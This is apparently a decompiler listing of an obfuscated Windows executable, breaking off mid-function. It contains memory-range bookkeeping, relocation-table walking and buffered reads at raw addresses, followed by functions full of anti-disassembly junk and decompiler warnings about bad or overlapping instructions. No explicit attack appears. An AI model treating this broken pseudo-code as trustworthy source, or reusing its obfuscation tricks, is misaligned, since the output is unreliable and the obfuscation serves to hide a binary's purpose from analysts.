    if ((short)uVar2 != 0) {
      uVar2 = FUN_0040db60((uint *)*piVar1,*param_2);
      *param_2 = uVar2;
      uVar2 = FUN_0040db80((int *)*piVar1,*param_3);
      *param_3 = uVar2;
      param_1[3] = piVar1;
      return CONCAT22((short)(uVar2 >> 0x10),1);
    }
  }
  *param_2 = *param_3 - 1;
  return uVar2 & 0xffff0000;
}



int * __cdecl FUN_0040d610(int *param_1,uint param_2,uint param_3,uint param_4)

{
  bool bVar1;
  undefined4 uVar2;
  uint uVar3;
  undefined3 extraout_var;
  
  if (param_1 == (int *)0x0) {
    return (int *)0x0;
  }
  do {
    uVar2 = FUN_0040dca0((uint *)*param_1,param_2,param_3);
    if ((short)uVar2 == 0) {
      bVar1 = FUN_0040db00((uint *)*param_1,param_3);
      if ((short)CONCAT31(extraout_var,bVar1) != 0) {
        return (int *)0x0;
      }
    }
    else {
      uVar3 = FUN_0040db30(*param_1,param_4);
      if ((short)uVar3 != 0) {
        return param_1;
      }
    }
    param_1 = (int *)param_1[1];
  } while (param_1 != (int *)0x0);
  return (int *)0x0;
}



void __cdecl FUN_0040d680(undefined4 *param_1,uint *param_2,uint *param_3,uint param_4)

{
  uint *puVar1;
  uint uVar2;
  undefined4 uVar3;
  uint uVar4;
  int iVar5;
  uint uVar6;
  undefined4 *puVar7;
  uint local_24;
  undefined4 local_20 [8];
  
  uVar2 = param_4;
  puVar1 = param_2;
  local_24 = *param_3;
  param_2 = (uint *)*param_2;
  puVar7 = local_20;
  for (iVar5 = 8; iVar5 != 0; iVar5 = iVar5 + -1) {
    *puVar7 = *param_1;
    param_1 = param_1 + 1;
    puVar7 = puVar7 + 1;
  }
  uVar3 = FUN_0040d580((undefined4 *)local_20[param_4],(uint *)&param_2,&local_24,param_4);
  if (((short)uVar3 != 0) && (uVar2 != 3)) {
    uVar6 = 0;
    puVar7 = local_20;
    do {
      if (uVar2 != uVar6) {
        uVar4 = FUN_0040d450((undefined4 *)*puVar7,(uint *)&param_2,&local_24);
        if ((short)uVar4 == 0) break;
      }
      uVar6 = uVar6 + 1;
      puVar7 = puVar7 + 1;
    } while ((int)uVar6 < 8);
  }
  *puVar1 = (uint)param_2;
  *param_3 = local_24;
  return;
}



void __cdecl FUN_0040d720(undefined4 *param_1,uint param_2)

{
  uint uVar1;
  undefined4 *puVar2;
  
  if (param_1 != (undefined4 *)0x0) {
    puVar2 = (undefined4 *)param_1[2];
    if (puVar2 == (undefined4 *)0x0) {
      puVar2 = (undefined4 *)*param_1;
    }
    else {
      while (uVar1 = FUN_0040dae0((uint *)*puVar2,param_2), (short)uVar1 == 0) {
        puVar2 = (undefined4 *)puVar2[2];
        if (puVar2 == (undefined4 *)0x0) {
          param_1[2] = 0;
          return;
        }
      }
    }
    param_1[2] = puVar2;
  }
  return;
}



void __cdecl
FUN_0040d760(char *param_1,uint param_2,uint param_3,uint param_4,uint param_5,undefined4 param_6)

{
  char *pcVar1;
  short sVar2;
  undefined4 uVar3;
  int iVar4;
  undefined4 *puVar5;
  int iVar6;
  uint uVar7;
  char *local_4;
  
  uVar7 = param_2;
  if (param_3 == 0) {
    return;
  }
  iVar6 = param_3 + (param_3 & 1);
  uVar3 = FUN_0040dcd0(param_2,iVar6 + -1 + param_2,param_4,param_5);
  pcVar1 = param_1;
  if ((short)uVar3 != 0) {
    FUN_0040bc10(param_1,uVar7,iVar6,3);
  }
  iVar4 = FUN_0040bde0(pcVar1);
  if (iVar4 == 0) {
    FUN_0041ab80((undefined4 *)pcVar1,8,&local_4,&param_3,(uint *)&param_1);
    puVar5 = (undefined4 *)FUN_0040f650(param_3);
    if (puVar5 == (undefined4 *)0x0) {
      return;
    }
    sVar2 = FUN_0040bbf0(pcVar1);
    if (sVar2 != 0) {
      local_4 = param_1;
    }
    FUN_0040c180((undefined4 *)pcVar1,(DWORD)local_4,param_3,puVar5);
    iVar4 = (int)puVar5 - (int)param_1;
    FUN_0040be00(pcVar1,puVar5);
    FUN_0040be50(pcVar1,iVar4);
    uVar7 = param_2;
    if (puVar5 == (undefined4 *)0x0) {
      return;
    }
  }
  iVar4 = FUN_0040be30(pcVar1);
  FUN_0040d8a0(pcVar1,uVar7,iVar4,iVar6,param_4,param_5,(short)param_6);
  return;
}



void __cdecl FUN_0040d870(char *param_1)

{
  FUN_0040bd80(param_1,3);
  return;
}



void __cdecl FUN_0040d880(char *param_1,uint param_2,uint param_3)

{
  FUN_0040bdb0(param_1,3,param_2,param_3);
  return;
}



void __cdecl
FUN_0040d8a0(char *param_1,int param_2,int param_3,int param_4,uint param_5,uint param_6,
            short param_7)

{
  uint *puVar1;
  uint uVar2;
  undefined4 uVar3;
  uint *puVar4;
  uint local_4;
  
  puVar4 = (uint *)(param_3 + param_2);
  local_4 = 0;
  puVar1 = (uint *)((int)puVar4 + param_4);
  do {
    if (puVar1 <= puVar4) {
      return;
    }
    uVar2 = puVar4[1];
    uVar3 = FUN_0040dcd0(*puVar4,*puVar4 + 0xfff,param_5,param_6);
    if ((short)uVar3 != 0) {
      FUN_0040d940(param_1,(ushort *)(puVar4 + 2),uVar2 - 8 >> 1,*puVar4,param_5,param_6);
      local_4 = local_4 + 1;
      if ((param_7 != 0) && (1 < local_4)) {
        return;
      }
    }
    puVar4 = (uint *)((int)puVar4 + puVar4[1]);
  } while( true );
}



void __cdecl
FUN_0040d940(char *param_1,ushort *param_2,int param_3,int param_4,uint param_5,uint param_6)

{
  uint uVar1;
  undefined4 uVar2;
  ushort uVar3;
  
  for (; param_3 != 0; param_3 = param_3 + -1) {
    switch(*param_2 >> 0xc) {
    default:
      uVar3 = 0;
      break;
    case 1:
    case 2:
      uVar3 = 2;
      break;
    case 3:
    case 4:
    case 5:
      uVar3 = 4;
    }
    if (uVar3 != 0) {
      uVar1 = (*param_2 & 0xfff) + param_4;
      uVar2 = FUN_0040dcd0(uVar1,uVar1 + uVar3,param_5,param_6);
      if ((short)uVar2 != 0) {
        FUN_0040bc10(param_1,uVar1,(uint)uVar3,3);
      }
    }
    param_2 = param_2 + 1;
  }
  return;
}



void __cdecl FUN_0040da00(undefined4 param_1,undefined4 param_2,undefined4 param_3)

{
  undefined4 *puVar1;
  
  puVar1 = (undefined4 *)FUN_0040f650(0xc);
  if (puVar1 != (undefined4 *)0x0) {
    *puVar1 = param_1;
    puVar1[1] = param_2;
    puVar1[2] = param_3;
  }
  return;
}



void __cdecl FUN_0040da30(undefined *param_1)

{
  FUN_0040f5e0(param_1);
  return;
}



void __cdecl FUN_0040da40(uint *param_1,uint param_2,int param_3)

{
  if (param_2 < *param_1) {
    *param_1 = param_2;
  }
  param_1[1] = param_1[1] + param_3;
  return;
}



void __cdecl FUN_0040da60(uint *param_1,uint *param_2)

{
  if (*param_2 < *param_1) {
    *param_1 = *param_2;
  }
  param_1[1] = param_1[1] + param_2[1];
  return;
}



uint __cdecl FUN_0040da80(uint *param_1,uint param_2,int param_3,uint param_4)

{
  uint uVar1;
  uint uVar2;
  
  uVar2 = *param_1;
  if ((uVar2 <= param_2) && (param_2 < param_1[1] + uVar2)) {
    uVar1 = param_3 + -1 + param_2;
    if ((uVar1 < uVar2) || (param_1[1] + uVar2 <= uVar1)) {
      if (param_1[2] == param_4) {
        param_1[1] = (param_3 + param_2) - uVar2;
        return CONCAT22((short)(uVar2 >> 0x10),1);
      }
    }
    else {
      uVar2 = param_1[2];
      if (uVar2 == param_4) {
        return CONCAT22((short)(uVar2 >> 0x10),1);
      }
    }
  }
  return uVar2 & 0xffff0000;
}



uint __cdecl FUN_0040dae0(uint *param_1,uint param_2)

{
  uint uVar1;
  
  uVar1 = 0;
  if ((param_1 != (uint *)0x0) && (uVar1 = *param_1, uVar1 <= param_2)) {
    return CONCAT22((short)(uVar1 >> 0x10),1);
  }
  return uVar1 & 0xffff0000;
}



bool __cdecl FUN_0040db00(uint *param_1,uint param_2)

{
  return param_2 < *param_1;
}



uint __cdecl FUN_0040db10(uint *param_1,uint param_2)

{
  uint uVar1;
  
  uVar1 = 0;
  if ((param_1 != (uint *)0x0) && (uVar1 = *param_1, uVar1 == param_2)) {
    return CONCAT22((short)(uVar1 >> 0x10),1);
  }
  return uVar1 & 0xffff0000;
}



uint __cdecl FUN_0040db30(int param_1,uint param_2)

{
  uint uVar1;
  
  uVar1 = 0;
  if ((param_1 != 0) && (uVar1 = *(uint *)(param_1 + 8), uVar1 == param_2)) {
    return CONCAT22((short)(uVar1 >> 0x10),1);
  }
  return uVar1 & 0xffff0000;
}



int __cdecl FUN_0040db50(int *param_1)

{
  return param_1[1] + *param_1;
}



uint __cdecl FUN_0040db60(uint *param_1,uint param_2)

{
  uint uVar1;
  
  uVar1 = *param_1;
  if (*param_1 <= param_2) {
    uVar1 = param_2;
  }
  return uVar1;
}



uint __cdecl FUN_0040db80(int *param_1,uint param_2)

{
  uint uVar1;
  
  uVar1 = param_1[1] + -1 + *param_1;
  if (param_2 < uVar1) {
    uVar1 = param_2;
  }
  return uVar1;
}



uint __cdecl FUN_0040dba0(int *param_1,uint param_2)

{
  uint uVar1;
  
  uVar1 = param_1[1] + *param_1;
  if ((uint)(param_1[1] + *param_1) <= param_2) {
    uVar1 = param_2;
  }
  return uVar1;
}



uint __cdecl FUN_0040dbc0(int *param_1,uint param_2)

{
  uint uVar1;
  
  uVar1 = *param_1 - 1U;
  if (param_2 < *param_1 - 1U) {
    uVar1 = param_2;
  }
  return uVar1;
}



undefined4 __cdecl FUN_0040dbe0(int *param_1,int param_2,int param_3,int param_4)

{
  undefined4 uVar1;
  
  uVar1 = 0;
  if (param_1[2] == param_4) {
    if ((param_2 == param_1[1] + *param_1) || (param_3 + param_2 == *param_1)) {
      uVar1 = 1;
    }
  }
  return uVar1;
}



undefined4 __cdecl FUN_0040dc20(int *param_1,int *param_2)

{
  undefined4 uVar1;
  
  uVar1 = 0;
  if (param_1[2] == param_2[2]) {
    if ((*param_2 == param_1[1] + *param_1) || (param_2[1] + *param_2 == *param_1)) {
      uVar1 = 1;
    }
  }
  return uVar1;
}



uint __cdecl FUN_0040dc60(uint *param_1,int *param_2,uint *param_3)

{
  uint uVar1;
  
  uVar1 = *param_1;
  if (uVar1 < (uint)(param_2[1] + *param_2)) {
    return CONCAT22((short)(uVar1 >> 0x10),1);
  }
  return (uint)(*param_3 < param_1[1] + uVar1);
}



undefined4 __cdecl FUN_0040dca0(uint *param_1,uint param_2,uint param_3)

{
  uint uVar1;
  
  uVar1 = *param_1;
  if (param_2 <= uVar1) {
    if (uVar1 <= param_3) {
      return 1;
    }
    if (param_2 < uVar1) {
      return 0;
    }
  }
  if (param_2 < param_1[1] + uVar1) {
    return 1;
  }
  return 0;
}



undefined4 __cdecl FUN_0040dcd0(uint param_1,uint param_2,uint param_3,uint param_4)

{
  undefined4 uVar1;
  
  uVar1 = 0;
  if (((((param_1 <= param_3) && (param_3 <= param_2)) ||
       ((param_1 <= param_4 && (param_4 <= param_2)))) ||
      ((param_3 <= param_1 && (param_1 <= param_4)))) ||
     ((param_3 <= param_2 && (param_2 <= param_4)))) {
    uVar1 = 1;
  }
  return uVar1;
}



undefined4 __fastcall FUN_0040dd10(undefined4 param_1,undefined2 param_2)

{
  undefined1 uVar1;
  char cVar2;
  undefined4 in_EAX;
  undefined2 *puVar3;
  undefined4 uVar4;
  undefined4 *unaff_EDI;
  undefined2 in_FPUControlWord;
  
  cVar2 = (char)in_EAX + '\x16';
  *unaff_EDI = CONCAT31((int3)((uint)in_EAX >> 8),cVar2);
  uVar1 = in(param_2);
  *(undefined1 *)((int)unaff_EDI + 5) = uVar1;
  puVar3 = (undefined2 *)
           (CONCAT31((int3)(CONCAT22((short)((uint)in_EAX >> 0x10),CONCAT11(0xb4,cVar2)) >> 8),cVar2
                    ) & 0xffffff6c);
  *puVar3 = in_FPUControlWord;
  uVar4 = in(0x6c);
  return CONCAT22((short)((uint)uVar4 >> 0x10),
                  CONCAT11((char)((uint)uVar4 >> 8) + *(char *)((int)puVar3 + 0xeb02ebdb),
                           (char)uVar4));
}



// WARNING: Instruction at (ram,0x0040de45) overlaps instruction at (ram,0x0040de44)
// 
// WARNING: Removing unreachable block (ram,0x0040de39)
// WARNING: Removing unreachable block (ram,0x0040de11)
// WARNING: Removing unreachable block (ram,0x0040dd93)
// WARNING: Removing unreachable block (ram,0x0040dd94)
// WARNING: Removing unreachable block (ram,0x0040dd79)
// WARNING: Removing unreachable block (ram,0x0040dda1)
// WARNING: Removing unreachable block (ram,0x0040dda9)
// WARNING: Removing unreachable block (ram,0x0040de1f)
// WARNING: Removing unreachable block (ram,0x0040de47)
// WARNING: Heritage AFTER dead removal. Example location: s0xfffffff8 : 0x0040de50
// WARNING: Restarted to delay deadcode elimination for space: stack

undefined2 __fastcall
FUN_0040dd3f(undefined4 param_1,int param_2,undefined4 param_3,undefined4 param_4,undefined4 param_5
            ,undefined4 param_6)

{
  code *pcVar1;
  byte *in_EAX;
  bool in_CF;
  bool bVar2;
  undefined1 uVar3;
  bool bVar4;
  undefined2 local_8;
  
  bVar4 = false;
  if (in_CF) goto LAB_0040dd70_1;
  while (bVar2 = false, bVar4) {
    bVar4 = CARRY1(*in_EAX,(byte)in_EAX);
    *in_EAX = *in_EAX + (byte)in_EAX;
  }
  while (!bVar2) {
LAB_0040dd70_1:
    bVar2 = true;
  }
  if (bVar2) goto LAB_0040dd98_1;
  uVar3 = false;
  while (!(bool)uVar3) {
LAB_0040dd98_1:
    uVar3 = true;
  }
  if (!(bool)uVar3) {
    uVar3 = true;
  }
  if (!(bool)uVar3) {
    pcVar1 = (code *)swi(0x20);
    (*pcVar1)();
  }
  if (!(bool)uVar3) {
    uVar3 = true;
  }
  if (!(bool)uVar3) {
    pcVar1 = (code *)swi(0x20);
    (*pcVar1)();
  }
  FUN_0040e192(param_5,(int)&param_3,&param_3,(byte *)param_5);
  if ((undefined1 *)0xffffffef < &stack0xffffffdc) goto LAB_0040de16_1;
  bVar4 = false;
  while (!bVar4) {
LAB_0040de16_1:
    bVar4 = true;
  }
  if (bVar4) goto LAB_0040de3e_1;
  bVar4 = false;
  while (!bVar4) {
LAB_0040de3e_1:
    bVar4 = true;
  }
  return local_8;
}



// WARNING: Instruction at (ram,0x0040e0a2) overlaps instruction at (ram,0x0040e0a1)
// 
// WARNING: Control flow encountered bad instruction data
// WARNING: Removing unreachable block (ram,0x0040e11d)
// WARNING: Removing unreachable block (ram,0x0040dfa9)
// WARNING: Removing unreachable block (ram,0x0040de87)
// WARNING: Removing unreachable block (ram,0x0040dfa1)
// WARNING: Removing unreachable block (ram,0x0040e125)
// WARNING: Removing unreachable block (ram,0x0040dfb5)
// WARNING: Removing unreachable block (ram,0x0040dfb0)
// WARNING: Removing unreachable block (ram,0x0040e16a)
// WARNING: Removing unreachable block (ram,0x0040e14a)
// WARNING: Removing unreachable block (ram,0x0040e096)
// WARNING: Removing unreachable block (ram,0x0040e0dd)
// WARNING: Removing unreachable block (ram,0x0040dfbb)
// WARNING: Removing unreachable block (ram,0x0040df21)
// WARNING: Removing unreachable block (ram,0x0040deb5)
// WARNING: Removing unreachable block (ram,0x0040deb2)
// WARNING: Removing unreachable block (ram,0x0040df07)
// WARNING: Removing unreachable block (ram,0x0040df2f)
// WARNING: Removing unreachable block (ram,0x0040dfbe)
// WARNING: Removing unreachable block (ram,0x0040e0a4)
// WARNING: Removing unreachable block (ram,0x0040e14d)
// WARNING: Removing unreachable block (ram,0x0040e15c)
// WARNING: Removing unreachable block (ram,0x0040defe)
// WARNING: Removing unreachable block (ram,0x0040def9)
// WARNING: Removing unreachable block (ram,0x0040dfdd)
// WARNING: Removing unreachable block (ram,0x0040dfd8)
// WARNING: Heritage AFTER dead removal. Example location: s0xffffffe4 : 0x0040e0cc
// WARNING: Removing unreachable block (ram,0x0040dfe3)
// WARNING: Removing unreachable block (ram,0x0040df04)
// WARNING: Removing unreachable block (ram,0x0040df56)
// WARNING: Removing unreachable block (ram,0x0040dfe6)
// WARNING: Removing unreachable block (ram,0x0040df2c)
// WARNING: Removing unreachable block (ram,0x0040e00a)
// WARNING: Removing unreachable block (ram,0x0040e00d)
// WARNING: Removing unreachable block (ram,0x0040e032)
// WARNING: Removing unreachable block (ram,0x0040e035)
// WARNING: Restarted to delay deadcode elimination for space: stack

undefined4 __fastcall FUN_0040de60(byte param_1,undefined4 param_2)

{
  int iVar1;
  undefined1 *puVar2;
  uint *puVar3;
  undefined2 uVar4;
  bool bVar5;
  ulonglong uVar6;
  undefined4 *in_stack_00000004;
  uint *in_stack_00000008;
  undefined4 local_20;
  uint local_1c;
  uint local_18;
  uint local_14;
  DWORD local_10;
  uint local_c;
  uint local_8;
  
  while( true ) {
    iVar1 = FUN_0041ab50(in_stack_00000004,1,local_10,&local_20,&local_18,&local_8);
    if (iVar1 == 0) {
      bVar5 = false;
      puVar3 = (uint *)0x0;
      if (((local_c & 0xffff) != 0) && (bVar5 = false, in_stack_00000008 != (uint *)0x0)) {
        bVar5 = true;
                    // WARNING: Bad instruction - Truncating control flow here
        *in_stack_00000008 = local_14;
        puVar3 = in_stack_00000008;
      }
      uVar4 = (undefined2)((uint)puVar3 >> 0x10);
      if (bVar5) goto LAB_0040e161_1;
      bVar5 = false;
      while (!bVar5) {
LAB_0040e161_1:
        bVar5 = true;
      }
      if (!bVar5) {
        uVar4 = 36999;
      }
      return CONCAT22(uVar4,1);
    }
    uVar6 = FUN_0040e44f();
    puVar2 = (undefined1 *)uVar6;
    local_c = CONCAT22(local_c._2_2_,(short)uVar6);
    bVar5 = false;
    if ((short)uVar6 == 0) break;
    bVar5 = CARRY4(local_14,local_1c);
    local_14 = local_14 + local_1c;
    if (bVar5) goto LAB_0040e0d4_1;
    bVar5 = false;
    while (!bVar5) {
LAB_0040e0d4_1:
      bVar5 = true;
    }
    local_10 = iVar1 + 0x28;
  }
  while (!bVar5) {
    bVar5 = true;
  }
  if (!bVar5) {
    puVar2 = &DAT_90870972;
  }
  return (uint)puVar2 & 0xffff0000;
}



// WARNING: Instruction at (ram,0x0040e31c) overlaps instruction at (ram,0x0040e31b)
// 
// WARNING: Removing unreachable block (ram,0x0040e419)
// WARNING: Removing unreachable block (ram,0x0040e3cc)
// WARNING: Removing unreachable block (ram,0x0040e340)
// WARNING: Removing unreachable block (ram,0x0040e310)
// WARNING: Removing unreachable block (ram,0x0040e278)
// WARNING: Removing unreachable block (ram,0x0040e1ad)
// WARNING: Removing unreachable block (ram,0x0040e26a)
// WARNING: Removing unreachable block (ram,0x0040e2ba)
// WARNING: Removing unreachable block (ram,0x0040e31e)
// WARNING: Removing unreachable block (ram,0x0040e34e)
// WARNING: Removing unreachable block (ram,0x0040e3da)
// WARNING: Removing unreachable block (ram,0x0040e427)
// WARNING: Removing unreachable block (ram,0x0040e375)
// WARNING: Removing unreachable block (ram,0x0040e1d4)
// WARNING: Removing unreachable block (ram,0x0040e2e1)
// WARNING: Removing unreachable block (ram,0x0040e306)
// WARNING: Removing unreachable block (ram,0x0040e39a)
// WARNING: Removing unreachable block (ram,0x0040e1f9)
// WARNING: Removing unreachable block (ram,0x0040e1fc)
// WARNING: Removing unreachable block (ram,0x0040e39d)
// WARNING: Removing unreachable block (ram,0x0040e309)
// WARNING: Removing unreachable block (ram,0x0040e3d1)
// WARNING: Removing unreachable block (ram,0x0040e315)
// WARNING: Removing unreachable block (ram,0x0040e3d7)
// WARNING: Removing unreachable block (ram,0x0040e31b)

uint __fastcall FUN_0040e192(undefined4 param_1,int param_2,undefined4 *param_3,byte *param_4)

{
  byte *pbVar1;
  bool bVar2;
  char *in_EAX;
  undefined3 extraout_var;
  char *pcVar3;
  uint uVar4;
  undefined2 uVar5;
  byte bVar7;
  int extraout_EDX;
  int iVar6;
  bool bVar8;
  undefined8 uVar9;
  ulonglong uVar10;
  undefined4 local_18;
  uint local_14;
  DWORD local_10;
  uint local_8;
  
  bVar2 = false;
  if (&stack0xfffffffc < (undefined1 *)0x14) goto LAB_0040e1a4_1;
  while (bVar8 = false, bVar2) {
    *in_EAX = *in_EAX + (char)in_EAX;
    pbVar1 = (byte *)(param_2 + 1);
    bVar7 = (byte)((uint)param_2 >> 8);
    bVar2 = CARRY1(*pbVar1,bVar7);
    *pbVar1 = *pbVar1 + bVar7;
  }
  while (!bVar8) {
LAB_0040e1a4_1:
    bVar8 = true;
  }
  local_10 = 0;
  while( true ) {
    uVar9 = FUN_0041ab50(param_3,1,local_10,&local_18,&local_14,&local_8);
    iVar6 = (int)((ulonglong)uVar9 >> 0x20);
    local_10 = (DWORD)uVar9;
    pcVar3 = (char *)0x0;
    if (local_10 == 0) break;
    bVar2 = FUN_0041ae50(param_3,local_10,param_4);
    pcVar3 = (char *)CONCAT31(extraout_var,bVar2);
    bVar2 = false;
    if (pcVar3 != (char *)0x0) goto code_r0x0040e271;
    local_10 = local_10 + 0x28;
  }
LAB_0040e2a5:
  bVar2 = false;
  if (local_10 == 0) {
    while (bVar8 = false, bVar2) {
      *pcVar3 = *pcVar3 + (char)pcVar3;
      pbVar1 = (byte *)(iVar6 + 1);
      bVar7 = (byte)((uint)iVar6 >> 8);
      bVar2 = CARRY1(*pbVar1,bVar7);
      *pbVar1 = *pbVar1 + bVar7;
    }
    while (!bVar8) {
      bVar8 = true;
    }
    if (!bVar8) {
      pcVar3 = &DAT_90870972;
    }
    uVar4 = (uint)pcVar3 & 0xffff0000;
  }
  else {
    bVar2 = false;
    while (!bVar2) {
      bVar2 = true;
    }
    uVar10 = FUN_0040e44f();
    uVar5 = (undefined2)(uVar10 >> 0x10);
    if ((undefined1 *)0xffffffe7 < &stack0xffffffc8) goto LAB_0040e41e_1;
    bVar2 = false;
    while (!bVar2) {
LAB_0040e41e_1:
      bVar2 = true;
    }
    if (!bVar2) {
      uVar5 = 36999;
    }
    uVar4 = CONCAT22(uVar5,(short)uVar10);
  }
  return uVar4;
code_r0x0040e271:
  while (!bVar2) {
    bVar2 = true;
  }
  iVar6 = extraout_EDX;
  if (!bVar2) {
    pcVar3 = &DAT_90870972;
  }
  goto LAB_0040e2a5;
}



// WARNING: Instruction at (ram,0x0040ea71) overlaps instruction at (ram,0x0040ea70)
// 
// WARNING: Control flow encountered bad instruction data
// WARNING: Removing unreachable block (ram,0x0040eac1)
// WARNING: Removing unreachable block (ram,0x0040eac9)
// WARNING: Removing unreachable block (ram,0x0040e7da)
// WARNING: Removing unreachable block (ram,0x0040e9ad)
// WARNING: Removing unreachable block (ram,0x0040ea3d)
// WARNING: Removing unreachable block (ram,0x0040e8f5)
// WARNING: Removing unreachable block (ram,0x0040e8db)
// WARNING: Removing unreachable block (ram,0x0040e70e)
// WARNING: Removing unreachable block (ram,0x0040e696)
// WARNING: Removing unreachable block (ram,0x0040e60a)
// WARNING: Removing unreachable block (ram,0x0040e5e2)
// WARNING: Removing unreachable block (ram,0x0040e57e)
// WARNING: Removing unreachable block (ram,0x0040e4d8)
// WARNING: Removing unreachable block (ram,0x0040e4b0)
// WARNING: Removing unreachable block (ram,0x0040e4b8)
// WARNING: Removing unreachable block (ram,0x0040e485)
// WARNING: Removing unreachable block (ram,0x0040e4a2)
// WARNING: Removing unreachable block (ram,0x0040e4ca)
// WARNING: Removing unreachable block (ram,0x0040e564)
// WARNING: Removing unreachable block (ram,0x0040e56c)
// WARNING: Removing unreachable block (ram,0x0040e539)
// WARNING: Removing unreachable block (ram,0x0040e58c)
// WARNING: Removing unreachable block (ram,0x0040e5f0)
// WARNING: Removing unreachable block (ram,0x0040e618)
// WARNING: Removing unreachable block (ram,0x0040e6a4)
// WARNING: Removing unreachable block (ram,0x0040e772)
// WARNING: Removing unreachable block (ram,0x0040e99f)
// WARNING: Removing unreachable block (ram,0x0040e985)
// WARNING: Removing unreachable block (ram,0x0040e98b)
// WARNING: Removing unreachable block (ram,0x0040e764)
// WARNING: Removing unreachable block (ram,0x0040e903)
// WARNING: Removing unreachable block (ram,0x0040ea73)
// WARNING: Removing unreachable block (ram,0x0040e7e8)
// WARNING: Removing unreachable block (ram,0x0040e556)
// WARNING: Removing unreachable block (ram,0x0040e92a)
// WARNING: Removing unreachable block (ram,0x0040ea4b)
// WARNING: Heritage AFTER dead removal. Example location: s0xfffffff4 : 0x0040e782
// WARNING: Removing unreachable block (ram,0x0040e735)
// WARNING: Removing unreachable block (ram,0x0040e5b3)
// WARNING: Removing unreachable block (ram,0x0040e4ff)
// WARNING: Removing unreachable block (ram,0x0040e63f)
// WARNING: Removing unreachable block (ram,0x0040e94f)
// WARNING: Removing unreachable block (ram,0x0040e9d4)
// WARNING: Removing unreachable block (ram,0x0040e952)
// WARNING: Removing unreachable block (ram,0x0040e75a)
// WARNING: Removing unreachable block (ram,0x0040e664)
// WARNING: Removing unreachable block (ram,0x0040e5d8)
// WARNING: Removing unreachable block (ram,0x0040e524)
// WARNING: Removing unreachable block (ram,0x0040e527)
// WARNING: Removing unreachable block (ram,0x0040e5db)
// WARNING: Removing unreachable block (ram,0x0040e667)
// WARNING: Removing unreachable block (ram,0x0040e80f)
// WARNING: Removing unreachable block (ram,0x0040ea65)
// WARNING: Removing unreachable block (ram,0x0040e75d)
// WARNING: Removing unreachable block (ram,0x0040e69b)
// WARNING: Removing unreachable block (ram,0x0040e55b)
// WARNING: Removing unreachable block (ram,0x0040e5e7)
// WARNING: Removing unreachable block (ram,0x0040e769)
// WARNING: Removing unreachable block (ram,0x0040e6a1)
// WARNING: Removing unreachable block (ram,0x0040e5ed)
// WARNING: Removing unreachable block (ram,0x0040e561)
// WARNING: Removing unreachable block (ram,0x0040e76f)
// WARNING: Removing unreachable block (ram,0x0040e615)
// WARNING: Removing unreachable block (ram,0x0040e589)
// WARNING: Removing unreachable block (ram,0x0040e834)
// WARNING: Removing unreachable block (ram,0x0040e837)
// WARNING: Restarted to delay deadcode elimination for space: stack

ulonglong FUN_0040e44f(void)

{
  byte *pbVar1;
  code *pcVar2;
  char *pcVar3;
  char *pcVar4;
  undefined2 extraout_var;
  byte bVar7;
  uint uVar5;
  char *pcVar6;
  undefined1 in_CF;
  bool bVar8;
  bool bVar9;
  undefined1 uVar10;
  undefined8 uVar11;
  char *in_stack_00000004;
  char *in_stack_00000008;
  char *in_stack_0000000c;
  byte *in_stack_00000010;
  char *in_stack_00000014;
  uint in_stack_00000018;
  char *local_1020;
  byte *local_101c;
  byte *local_1018;
  int local_1014;
  byte *local_1010;
  byte local_100c [4072];
  
  uVar11 = FUN_0040ff40();
  DAT_0042cf38 = (char *)0x0;
  if (!(bool)in_CF) {
    in_CF = true;
  }
  if (!(bool)in_CF) {
    pcVar2 = (code *)swi(0x20);
    uVar11 = (*pcVar2)();
  }
  if (!(bool)in_CF) {
    in_CF = true;
  }
  if (!(bool)in_CF) {
    pcVar2 = (code *)swi(0x20);
    uVar11 = (*pcVar2)();
  }
  pcVar6 = (char *)((ulonglong)uVar11 >> 0x20);
  pcVar4 = (char *)uVar11;
  if ((bool)in_CF) goto LAB_0040e4a7_1;
  bVar8 = false;
  while (!bVar8) {
LAB_0040e4a7_1:
    bVar8 = true;
  }
  if (bVar8) goto LAB_0040e4cf_1;
  pcVar4 = &DAT_90870972;
  bVar8 = false;
  while (!bVar8) {
LAB_0040e4cf_1:
    bVar8 = true;
  }
  if (!bVar8) {
    pcVar4 = &DAT_90870972;
  }
  while (pcVar3 = DAT_0042cf38, in_stack_0000000c != (char *)0x0) {
    if (in_stack_0000000c < (char *)0x1000) {
      local_1020 = in_stack_0000000c;
      pcVar4 = in_stack_0000000c;
    }
    else {
      local_1020 = (char *)0x1000;
    }
    uVar5 = in_stack_00000018 & 0xffff;
    bVar8 = false;
    if (uVar5 == 0) {
      FUN_0040c180((undefined4 *)in_stack_00000004,(DWORD)in_stack_00000008,(uint)local_1020,
                   (undefined4 *)local_100c);
    }
    else {
      while (bVar9 = false, bVar8) {
        *pcVar4 = *pcVar4 + (char)pcVar4;
        pbVar1 = (byte *)(uVar5 + 1);
        bVar7 = (byte)(uVar5 >> 8);
        bVar8 = CARRY1(*pbVar1,bVar7);
        *pbVar1 = *pbVar1 + bVar7;
      }
      while (!bVar9) {
        bVar9 = true;
      }
      FUN_0040c180((undefined4 *)in_stack_00000004,(DWORD)in_stack_00000010,(uint)local_1020,
                   (undefined4 *)local_100c);
    }
    if ((undefined1 *)0xffffffef < &stack0xffffffe0) goto LAB_0040e7df_1;
    bVar8 = false;
    while (!bVar8) {
LAB_0040e7df_1:
      bVar8 = true;
    }
    local_1010 = in_stack_00000010;
    while ((local_1010 < in_stack_00000010 + -1 + (int)local_1020 &&
           (local_101c = in_stack_00000010 + -1 + (int)local_1020,
           uVar5 = FUN_0040bc80(in_stack_00000004,(uint *)&local_1010,(uint *)&local_101c,4,1),
           (uVar5 & 0xffff) != 0))) {
      local_1014 = (int)local_1010 - (int)in_stack_00000010;
      local_1018 = (byte *)(((int)local_101c - (int)local_1010) + 1);
      bVar8 = false;
      if (0xfffffffe < (uint)((int)local_101c - (int)local_1010)) goto LAB_0040e8d2_1;
      while (bVar9 = false, bVar8) {
        bVar7 = *local_1018 + (byte)local_1018;
        bVar8 = CARRY1(*local_1018,(byte)local_1018) || 0xfe < bVar7;
        *local_1018 = bVar7 + 1;
      }
      while (!bVar9) {
LAB_0040e8d2_1:
        bVar9 = true;
      }
      if (bVar9) goto LAB_0040e8fa_1;
      bVar8 = false;
      while (!bVar8) {
LAB_0040e8fa_1:
        bVar8 = true;
      }
      FUN_0040eae8(CONCAT22(extraout_var,(ushort)local_1018),local_1014,local_100c + local_1014,
                   (ushort)local_1018);
      if ((undefined1 *)0xfffffff7 < &stack0xffffffe8) goto LAB_0040e97c_1;
      bVar8 = false;
      while (!bVar8) {
LAB_0040e97c_1:
        bVar8 = true;
      }
      if (bVar8) goto LAB_0040e9a4_1;
